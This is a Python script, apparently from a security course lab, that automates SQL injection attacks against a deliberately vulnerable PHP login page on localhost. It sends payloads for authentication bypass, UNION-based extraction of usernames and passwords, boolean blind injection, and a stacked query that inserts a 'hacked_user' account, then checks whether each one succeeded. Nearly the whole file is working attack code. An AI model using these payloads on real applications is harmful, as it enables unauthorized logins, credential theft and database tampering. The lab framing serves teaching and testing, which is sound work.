import requests
import sys

url = "http://localhost/vulnerable_app/authentication.php"

def print_result(title, payload_user, payload_pass, response_text):
    print(f"\n{'='*60}\n[ATTACK] {title}\n{'='*60}")
    print(f"Username Payload: {payload_user}")
    print(f"Password Payload: {payload_pass}")
    
    # Check what the response indicates
    success = False
    
    if "Login Successful!" in response_text or "Database Modification Executed!" in response_text:
        success = True
        print("\n[+] SUCCESS! Application accepted the payload.")
    else:
        print("\n[-] FAILED or NEGATIVE condition met.")
        
    # Extract important snippet from response to prove it worked
    if "Login Successful!" in response_text:
        print("    -> Application State: 'Login Successful!'")
    if "Matched User Records:" in response_text:
        print("    -> Application State: Data Extracted (Multiple records shown)")
    if "Database Modification Executed!" in response_text:
        print("    -> Application State: Database Modification Executed!")
    if "Login Failed!" in response_text:
        print("    -> Application State: 'Login Failed!'")
        
    return success

def run_attack(title, username, password):
    data = {
        'username': username,
        'password': password
    }
    try:
        response = requests.post(url, data=data)
        return print_result(title, username, password, response.text)
    except requests.exceptions.ConnectionError:
        print(f"\n[!] ERROR: Could not connect to {url}.")
        print("[!] Make sure XAMPP is running and Apache/MySQL are started.")
        sys.exit(1)

if __name__ == "__main__":
    print("============================================================")
    print(" SQL Injection Attack Runner - SNS Lab 5 (Phase 2)          ")
    print(f" Target URL: {url}")
    print("============================================================")
    print("If XAMPP is running, this script will execute all required attacks.")
    
    # 1. Authentication Bypass
    run_attack(
        "1. Authentication Bypass",
        "admin' #",
        "anything"
    )
    
    # 2. Union-Based Injection
    run_attack(
        "2. Union-Based Injection",
        "nonexistent' UNION SELECT username, password FROM users #",
        "anything"
    )
    
    # 3. Blind SQL Injection (True Condition)
    run_attack(
        "3a. Blind SQL Injection (True Condition: 1=1)",
        "admin' AND (SELECT 1)=1 #",
        "anything"
    )
    
    # 3. Blind SQL Injection (False Condition)
    run_attack(
        "3b. Blind SQL Injection (False Condition: 1=2)",
        "admin' AND (SELECT 1)=2 #",
        "anything"
    )
    
    # 4. Database Modification Attack
    run_attack(
        "4. Database Modification Attack (Insert New User)",
        "admin'; INSERT INTO users (username, password) VALUES ('hacked_user', 'hacker123'); #",
        "anything"
    )
    
    # Verify Modification
    print(f"\n{'='*60}\n[VERIFICATION] Logging in as new user\n{'='*60}")
    run_attack(
        "Verify Database Modification",
        "hacked_user",
        "hacker123"
    )
    
    print("\n\nAll automated attacks executed. Check the output above to verify success.")
